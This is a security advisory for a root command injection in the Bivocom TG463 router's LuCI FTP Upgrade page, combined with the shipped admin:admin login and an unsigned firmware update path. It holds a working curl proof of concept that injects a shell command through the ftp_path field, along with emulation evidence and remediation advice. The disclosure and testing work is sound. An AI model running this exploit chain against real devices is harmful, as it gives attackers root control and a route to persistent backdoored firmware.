# Bivocom TG463 — Root command injection in the LuCI "FTP Upgrade" page (reachable with the shipped `admin:admin` web credential), on an update path without signature verification

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-78 OS Command Injection (primary); CWE-798 Use of Hard-coded Default Credentials; CWE-347 Improper Verification of Cryptographic Signature |
| CVSS 3.1 | 7.2 `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` for the injection itself (LuCI admin session required). 9.8 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` on units that still use the shipped `admin:admin` credential (accepted by the unmodified image, see below) |
| Affected firmware | `Standard-Firmware-of-TG463.zip` → `Bivocom463-63.1.0.21.img` (firmware 63.1.0.21, OpenWrt Chaos Calmer 15.05 base, MT7621, Linux 3.10.14) |
| SHA-256 | zip `8a2a7f85993151dd295b937d41d77a0008fc6eae6b68b3df6849145acfa10da6`, img `db7c461c618a5ea53bfd4b71fe8b44ded2464b7a5c0b0c1ac354208d5aadfecb` |
| Vendor | Bivocom |
| Firmware ID | B06-16 |
| Report date | 2026-12-29 |

## Summary
The LuCI controller that implements the **FTP Upgrade** page (`Administrate → FTP Upgrade`) builds a
`curl` shell command by concatenating five raw POST fields (`ftp_ip`, `ftp_port`, `ftp_path`,
`ftp_username`, `ftp_password`) and runs it with `luci.sys.call(cmd)`, which is `os.execute()` —
i.e. `/bin/sh -c`. Any of the five fields therefore ends the `curl` argument and runs arbitrary
commands as root, because uhttpd executes LuCI as uid 0. The page needs a LuCI session of the
`admin` account, but the firmware image ships that account with the password `admin`, so on a device
whose web password was never changed an attacker who can reach TCP/80 gets a root shell without any
credential of their own. The image the page downloads is afterwards handed to `/sbin/sysupgrade`,
whose only gate is a `strstr()` on the 32-byte image-name field of the uImage header, so a
permanently backdoored firmware can be installed through the same page.

## Vulnerability Details

**1. Injection sink.** `/usr/lib/lua/luci/controller/admin/administrate.lua`, function
`action_ftp_upgrade()` (route `/cgi-bin/luci/admin/administrate/ftp_upgrade`, registered at
line 28). Lines 392-396:

![image](image/1.png)

`luci.sys.call` is defined in `/usr/lib/lua/luci/sys.lua:55-57` as
`function call(...) return os.execute(...) / 256 end`, so the string is executed by the shell
unquoted. A value such as `ftp_path=x; <cmd>; #` yields
`curl ftp://HOST:PORT/x; <cmd>; # -u USER:PASS -o /tmp/firmware.img >/dev/null`: `curl` fails
fast, `<cmd>` runs, the rest is a comment. Line 395 additionally runs `killall curl` on every
submission. None of the other shell sinks in this file concatenate strings (they use `%q` or `%d`).

**2. Who can reach it.** The `admin` node carries `page.sysauth = "admin"` /
`sysauth_authenticator = "htmlauth"` (`/usr/lib/lua/luci/controller/admin/index.lua:28-29`);
`htmlauth` validates the `username`/`password` form fields with `luci.sys.user.checkpasswd`
(`dispatcher.lua:147-159`), and a cookie session must also carry the per-session `;stok=` token in
the URL (`dispatcher.lua:347-357`). So the precondition is a valid password of the `admin` account.
The shipped `etc/shadow` contains `admin:$1$KrFBx592$fReY2cLVVAwNM2eXEbTrW1:16415:0:99999:7:::`
and `etc/passwd` lists `admin` as uid 0 (`admin:x:0:0:root:/root:/bin/false`). That hash is
MD5-crypt of the string `admin` with salt `KrFBx592` (recomputed offline with `crypt(3)`;
`$1$KrFBx592$fReY2cLVVAwNM2eXEbTrW1`). Nothing in the image changes it: the only shadow-related
boot script is `etc/uci-defaults/10_migrate-shadow` (moves the *root* hash), and the "No password
set!" banner in `view/home.htm:174` only looks at the `root` account. The login form pre-fills the
username `admin`. The default firewall rejects WAN-side input, so the page is reachable from the LAN
side (or wherever remote management has been enabled).

**3. What the update path verifies.** After the download the handler calls `image_supported()`
(line 406) → `platform_check_image` and, on the next step, `fork_exec("... /sbin/sysupgrade
/tmp/firmware.img")` (line 437):

![image](image/2.png)

`/sbin/sysupgrade:184-194` runs the check and exits on failure (unless `-F`/`--force`), then
switches to a ramdisk and calls `platform_do_upgrade` → `mtd write $1 Firmware; reboot`.
`platform_check_image` only runs `/usr/sbin/verify_image $1 $ARCH` (3,047-byte MIPS ELF,
sha256 `294617282cc0200c7b1e11304e2a943fa29c09ad9c4f3c117cb09b9a9896528d`). Its `main()` reads the
first 64 bytes of the file and returns 0 iff `strstr(ih_name, argv[2])` finds the platform string
(`MT7621` or `MT7628`) in the 32-byte name field at header offset 0x20:

![image](image/3.png)

The 9 PLT imports are `printf`, `puts`, `memcpy`, `strstr`, `read`, `open`, `close`,
`__register_frame_info`, `__deregister_frame_info`: no digest, CRC or signature routine exists in
the gate, and no public key for firmware signing is shipped (`usign` is used for opkg only). The
CRC checker `/usr/sbin/firmware_verify` is copied into the upgrade ramdisk by
`/lib/upgrade/common.sh:74` but no script or binary calls it.

## Proof of Concept
Full scripts: `poc/` (driver `poc/run_poc.py`, payloads in `poc/lab/`). Minimal equivalent with curl
(the captured run used the Python driver with the longer payload visible in the screenshot):

```sh
# 1. log in with the shipped credential; the reply carries the session cookie and the ;stok= token
TOKEN=$(curl -si -c jar -d 'username=admin&password=admin' http://192.168.1.1/cgi-bin/luci \
         | grep -o 'stok=[a-f0-9]*' | head -1 | cut -d= -f2)
# 2. FTP Upgrade form: ftp_path closes the curl argument and appends a command
curl -si -b jar --data-urlencode 'save_config=2' --data-urlencode 'ftp_flash=2' \
     --data-urlencode 'ftp_ip=127.0.0.1' --data-urlencode 'ftp_port=2121' \
     --data-urlencode 'ftp_username=u' --data-urlencode 'ftp_password=p' \
     --data-urlencode 'ftp_path=x; id > /www/poc.txt; #' \
     "http://192.168.1.1/cgi-bin/luci/;stok=$TOKEN/admin/administrate/ftp_upgrade"
# 3. read the result
curl -s http://192.168.1.1/poc.txt          # uid=0(admin) gid=0(root)
```

The same POST without a session cookie returns the login page ("Authorization Required") and
executes nothing — confirmed as a negative control in the run below.

## Emulation Verification
Level `full_system`, status `confirmed` (QEMU 10.2.1; arch mipsel).

* **Boot.** The SquashFS at offset `0x200000` of `Bivocom463-63.1.0.21.img` was extracted and
  packed by `poc/pack.py` into an initramfs **byte for byte** (no vendor file changed; additions:
  4 device nodes, `mii.ko`/`pcnet32.ko` for the emulated NIC, `/lab/start`, `/lab/observe`).
  `qemu-system-mipsel -M malta -cpu 24Kf -m 256 -accel tcg -kernel vmlinux-4.19.0-21-4kc-malta
  -initrd vendor.cpio.gz -append "console=ttyS0,115200 rdinit=/lab/start rootfstype=ramfs" -nic
  user,model=pcnet,restrict=on,hostfwd=tcp:127.0.0.1:<port>-192.168.1.1:80`. `/lab/start` configures
  `eth0` and `exec`s the vendor `/sbin/init` (procd); the firmware's own init scripts start
  uhttpd, and the console prints `System boot complete !!!` after 27 s. One VM at a time; it was
  stopped with SIGTERM afterwards and no `qemu-system` process of this run remained.
* **Driver.** `poc/pack.py <rootfs> vendor.cpio.gz ~/datasets/kernels/malta_419_modules poc/lab none`
  builds the initramfs; `poc/run_poc.py <out> vendor.cpio.gz vmlinux admin "$(cat poc/lab/payload1.txt)"
  "$(cat poc/lab/payload2.txt)"` boots it and drives the requests. Raw captures:
  `emulation_evidence/poc/run_l1_fullsystem/` (`vm.log`, `poc_http.txt`, `observer.log`,
  `console.log`, `result.json`).
* **Observed.** (1) the injection POST without a cookie → HTTP 200, login page; marker file → 404.
  (2) `POST /cgi-bin/luci` with `username=admin&password=admin` → session cookie + `;stok=` token
  (**shipped credential accepted by the unmodified image**). (3) `GET .../ftp_upgrade` → the form.
  (4) authenticated POST with the injected `ftp_path` → HTTP 200 ("The uploaded image file does
  not contain a supported format", because the payload cut `curl` short and no image was
  downloaded, so `sysupgrade` was not reached). (5) `GET /b0616_poc.txt` → the injected command's
  output: **`uid=0(admin) gid=0(root)`**, parent `/usr/bin/lua /www/cgi-bin/luci`, grandparent
  `/usr/sbin/uhttpd`. (6) A second POST built a forged 2,531-byte file (zero magic, name
  `FORGED-B0616 MT7628 MT7621 image`) in the guest and ran the vendor gate on it:
  `platform_check_image(forged) rc=0`. (`sh: bad number` comes from `platform.sh:4`, `$ARGC` is
  unset outside sysupgrade; `id` prints the name of the first uid-0 passwd entry, which is `admin`.)

![image](image/4_emulation.png)

Level `user_mode` (same status): the unmodified `/usr/sbin/verify_image` under
`qemu-mipsel -L rootfs -E PATH=/no-such-dir` (`poc/l2_verify_image.py`, output in
`emulation_evidence/poc/run_l2_qemu_user/l2_verify_image.txt`) accepts a forged 64-byte header
plus 4,096 junk bytes whose name contains `MT7621` or `MT7628` (exit 0) and rejects the same blob
with another name (exit 1).

![image](image/5_emulation.png)

| Static claim | Observed |
|---|---|
| Handler needs an `admin` session | unauthenticated POST → login page, nothing executed |
| Shipped `admin` hash = `admin` | login `admin`/`admin` accepted on the pristine image |
| `ftp_path` reaches `/bin/sh -c` as root | marker written by the injected command: `uid=0(admin) gid=0(root)` |
| Gate = name substring only | `platform_check_image` rc=0 on a forged image; `verify_image` rc=0/1 by name only |

Not verified: real MT7621 hardware and flash (`mtd write` was deliberately not triggered), the
bootloader (not part of the image), WAN-side exposure, the vendor `upgraded` daemon (no start link in
`etc/rc.d` and no `upgraded` process in the emulated process list; the batch analysis reports for it
were not re-tested). The earlier pass in `emulation_evidence/` (root level) had only reached the
unauthenticated login page.

## Impact
An attacker on a network segment that can reach the web UI takes full control of the router as
root: arbitrary commands, configuration and credential theft, traffic interception/redirect
(the device is a VPN/gateway appliance with OpenVPN, IPsec, PPTP/L2TP services), and persistence by
installing a modified firmware image, which the update path accepts as long as its header name
contains `MT7621`. Devices still using `admin:admin` need no prior access at all. Because the same
account is uid 0 and telnet is enabled in the shipped configuration (`enable_telnet 1`), the
command injection is also a path to all other services on the device.

## Suggested Remediation
1. Do not build shell commands from form input: pass the FTP settings to curl through an argument
   vector (e.g. `nixio.fs`/`luci.sys.exec` with a fixed command and validated, quoted options), and
   validate `ftp_ip`/`ftp_port`/`ftp_path` against a strict whitelist.
2. Ship a unique per-device or forced-change admin password (reject the shipped `admin:admin`
   until changed) and drop privileges for LuCI/CGI where possible.
3. Verify firmware signatures (e.g. `usign`/`ucert` with an on-device public key) in
   `platform_check_image` before `mtd write`, and remove the `-F` bypass from production builds.

## References
- Firmware URL: https://www.bivocom.com/wp-content/uploads/2024/03/Standard-Firmware-of-TG463.zip
- Firmware ID: B06-16
- Static analysis: `~/FirmwareUpdateAudit/analysis_batch_06/runs/B06-16/report.md` (verdict NO_VERIFY)

## Verification notes
Everything below was re-checked against the downloaded zip (sha256 above); screenshots 1-3 show the
extracted files / binary, screenshots 4-5 real QEMU output.

* Confirmed from the original report: sink `administrate.lua:392-396` (five unfiltered fields,
  `luci.sys.call`), `platform.sh:10` / `:15`, `sysupgrade:184-194`, `common.sh:74`,
  `verify_image` at 0x400670 with 9 JMPREL entries, the header name `1 MIPS MT7621 Linux-3.10.14`,
  and the FTP page defaults (`isodev.picp.net:9010`, `admin`/`123456`) seen in the emulated form.
* **New in this pass:** the web account `admin` (uid 0) ships with password `admin` — static hash
  match and dynamic login on the unmodified rootfs. The original report only noted the `root` hash
  and did not identify the LuCI login account.
* Correction: the original report suggests the page may be abusable "via CSRF". The session cookie
  is only sent for paths below `/cgi-bin/luci/;stok=<token>` and the dispatcher compares that token
  for cookie sessions, so a blind cross-site POST is not a practical path; the realistic
  precondition is the admin password (trivially satisfied by the shipped default).
* The two earlier boot attempts of this session were aborted by bugs in my driver (helper name
  clash, token parsing), not by the firmware; their logs were discarded. A third boot with a lab
  password hash produced the same result (`emulation_evidence/poc/run_l1_fullsystem_labhash/`)
  before the hook-free run was done.
* The `upgraded` daemon findings (plaintext FTP/TCP, MD5 not bound to the flashed file) come from
  the batch analysis and were not re-verified here.
